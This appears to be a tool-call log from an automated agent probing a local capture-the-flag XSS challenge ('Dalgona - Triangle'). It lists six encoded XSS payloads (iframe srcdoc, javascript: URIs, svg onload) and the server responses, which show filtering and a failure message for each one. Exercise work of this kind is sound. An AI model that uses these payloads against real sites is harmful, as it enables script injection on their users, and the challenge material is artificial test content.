# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Call ID**: 3ETGgSXuTd6qPP546HAAUdoXHvZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%3E%3Ciframe/srcdoc=%22%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E
    /page?name=%22%3E%3Ciframe/src=%22javascript:alert('XSS')%22%3E
    /page?name=%22%3E%3Cobject/data=%22data:text/html,%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E
    /page?name=%22%3E%3Cembed/src=%22javascript:alert('XSS')%22%3E
    /page?name=%22%3E%3Csvg/onload=var%20i=document.createElement('iframe');i.srcdoc='%3Cscript%3Ealert(%22XSS%22)%3C/script%3E';document.body.appendChild(i)%3E
    /page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%22XSS%22)')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/6] /page?name=%22%3E%3Cobject/data=%22data:text/html,%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E -> Status: 200, Size: 1051 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%22XSS%22)')%3E -> Status: 200, Size: 1046 bytes
[info] [2/6] /page?name=%22%3E%3Ciframe/src=%22javascript:alert('XSS')%22%3E -> Status: 200, Size: 1033 bytes
[info] [5/6] /page?name=%22%3E%3Csvg/onload=var%20i=document.createElement('iframe');i.srcdoc='%3Cscript%3Ealert(%22XSS%22)%3C/script%3E';document.body.appendChild(i)%3E -> Status: 200, Size: 1112 bytes
[info] [4/6] /page?name=%22%3E%3Cembed/src=%22javascript:alert('XSS')%22%3E -> Status: 200, Size: 1032 bytes
[info] [1/6] /page?name=%22%3E%3Ciframe/srcdoc=%22%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E -> Status: 200, Size: 1038 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1406566440.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%22%3E%3Cobject/data=%22data:text/html,%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E
Status: 200
Size: 1051 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:40:58 GMT
Content-Length: 1051


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">bject/data="data:text/html,cript>alert()script>">">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">bject/data="data:text/html,cript>alert()script>">">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%22XSS%22)')%3E
Status: 200
Size: 1046 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:40:58 GMT
Content-Length: 1046


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.open('javascript:alert()')>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.open('javascript:alert()')>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Ciframe/src=%22javascript:alert('XSS')%22%3E
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:40:58 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">frame/src="javascript:alert()">">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">frame/src="javascript:alert()">">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=var%20i=document.createElement('iframe');i.srcdoc='%3Cscript%3Ealert(%22XSS%22)%3C/script%3E';document.body.appendChild(i)%3E
Status: 200
Size: 1112 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:40:58 GMT
Content-Length: 1112


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=var i=document.createElement('iframe');i.srcdoc='cript>alert()script>';document.body.appendChild(i)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=var i=document.createElement('iframe');i.srcdoc='cript>alert()script>';document.body.appendChild(i)>">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Cembed/src=%22javascript:alert('XSS')%22%3E
Status: 200
Size: 1032 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:00 GMT
Content-Length: 1032


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">mbed/src="javascript:alert()">">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">mbed/src="javascript:alert()">">
  24 |                 </form>
  25 |             </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Ciframe/srcdoc=%22%3Cscript%3Ealert('XSS')%3C/script%3E%22%3E
Status: 200
Size: 1038 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:00 GMT
Content-Length: 1038


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">frame/srcdoc="cript>alert()script>">">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">frame/srcdoc="cript>alert()script>">">
  24 |                 </form>
  25 |             </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%22%3E%3Cobject/data=%22data:text/...   200      1051      
[info] 6      /page?name=%22%3E%3Csvg/onload=window.open('j...   200      1046      
[info] 2      /page?name=%22%3E%3Ciframe/src=%22javascript:...   200      1033      
[info] 5      /page?name=%22%3E%3Csvg/onload=var%20i=docume...   200      1112      
[info] 4      /page?name=%22%3E%3Cembed/src=%22javascript:a...   200      1032      
[info] 1      /page?name=%22%3E%3Ciframe/srcdoc=%22%3Cscrip...   200      1038      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
